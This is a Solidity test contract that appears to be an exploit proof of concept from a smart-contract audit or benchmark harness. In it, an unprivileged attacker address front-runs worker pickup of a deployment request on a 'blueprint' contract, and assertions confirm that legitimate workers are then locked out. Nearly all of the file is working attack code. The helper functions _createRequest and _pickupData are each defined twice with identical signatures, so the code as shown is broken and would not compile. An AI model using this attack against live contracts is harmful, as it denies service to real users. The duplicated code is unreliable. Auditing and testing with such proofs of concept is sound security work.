// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.26;
import "./ExhibitHarness.sol";

contract Exploit_213_L10_r1 is ExhibitHarness {
    address internal constant ATTACKER = address(0xBEEF);
    address internal constant WORKER1 = address(0x1111);
    address internal constant WORKER2 = address(0x2222);

    function _createRequest(address user, bytes32 pid) internal returns (bytes32 reqId) {
        vm.prank(user);
        reqId = blueprint.createProjectIDAndDeploymentRequest(
            pid, "base64ProposalData", "https://app.crestal.network"
        );
    }

    function _pickupData(bytes32 pid, bytes32 reqId) internal pure returns (bytes memory) {
        return abi.encodeWithSignature("submitDeploymentRequest(bytes32,bytes32)", pid, reqId);
    }

    function exploit() internal override {
        _impact("token_decimals", 18);
        _impact("cond_front_run", 1);
        _attacker(ATTACKER);

        bytes32 pid1 = keccak256("dos-project-1");
        bytes32 pid2 = keccak256("dos-project-2");

        bytes32 req1 = _createRequest(WORKER1, pid1);
        bytes32 req2 = _createRequest(WORKER1, pid2);

        // Before probe: a legitimate worker picks up request #1 successfully.
        vm.prank(WORKER1);
        bool okBefore = _probe("workerPickup", address(blueprint), _pickupData(pid1, req1));
        assertTrue(okBefore, "legit pickup failed before attack");

        // Attack: unprivileged attacker claims request #2 as worker.
        vm.prank(ATTACKER);
        bool accepted = blueprint.submitDeploymentRequest(pid2, req2);
        assertTrue(accepted, "attacker was not accepted as worker");

        // After probe: a fresh legitimate worker can no longer pick up request #2.
        vm.prank(WORKER2);
        bool okAfter = _probe("workerPickup", address(blueprint), _pickupData(pid2, req2));
        assertFalse(okAfter, "request still pickable after attacker claimed it");
    }

    function _createRequest(address user, bytes32 pid) internal returns (bytes32 reqId) {
        vm.prank(user);
        reqId = blueprint.createProjectIDAndDeploymentRequest(
            pid, "base64ProposalData", "https://app.crestal.network"
        );
    }

    function _pickupData(bytes32 pid, bytes32 reqId) internal pure returns (bytes memory) {
        return abi.encodeWithSignature("submitDeploymentRequest(bytes32,bytes32)", pid, reqId);
    }
}
